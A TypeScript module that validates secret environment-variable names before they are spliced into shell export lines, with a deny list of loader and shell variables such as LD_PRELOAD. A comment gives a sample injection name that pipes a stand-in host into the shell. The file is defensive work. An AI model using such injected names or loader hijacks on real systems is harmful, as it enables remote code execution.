/**
 * Environment-variable names for secrets.
 *
 * The secret shell wrapper `eval`s `export NAME='value'` lines produced by the
 * secret broker. The value is single-quote escaped, but the NAME is spliced in
 * verbatim, so an unvalidated name such as `X=1; curl evil|sh; #` is command
 * injection. Names are therefore validated on every write path (create, update,
 * bundle import) and again by the broker before anything reaches a shell.
 */
const ENV_VAR_NAME = /^[A-Za-z_][A-Za-z0-9_]{0,127}$/

/** Names that would change how the shell or dynamic loader behaves. */
const RESERVED_ENV_VARS = new Set([
  'PATH', 'IFS', 'SHELL', 'HOME', 'PWD', 'OLDPWD', 'BASH_ENV', 'ENV', 'PS1', 'PS4',
  'PROMPT_COMMAND', 'SHELLOPTS', 'BASHOPTS', 'CDPATH', 'GLOBIGNORE', 'LD_PRELOAD',
  'LD_LIBRARY_PATH', 'DYLD_INSERT_LIBRARIES', 'DYLD_LIBRARY_PATH', 'NODE_OPTIONS',
  '_20X_SB_PORT', '_20X_SB_TOKEN', '_20X_REAL_SHELL'
])

export function isValidSecretEnvVarName(name: unknown): name is string {
  return typeof name === 'string' && ENV_VAR_NAME.test(name) && !RESERVED_ENV_VARS.has(name.toUpperCase())
}

export function assertValidSecretEnvVarName(name: unknown): asserts name is string {
  if (!isValidSecretEnvVarName(name)) {
    throw new Error(
      'Invalid environment variable name. Use letters, digits and underscores only, starting with a letter or underscore, and avoid reserved names such as PATH or LD_PRELOAD.'
    )
  }
}

/** Validate again at shell serialization for legacy database rows. */
export function secretShellExports(values: Record<string, string>, onInvalid?: (name: string) => void): string {
  return Object.entries(values).filter(([name]) => {
    if (isValidSecretEnvVarName(name)) return true
    onInvalid?.(name)
    return false
  })
      .map(([k, v]) => `export ${k}='${v.replace(/'/g, "'\\''")}'`)
      .join('\n')
}
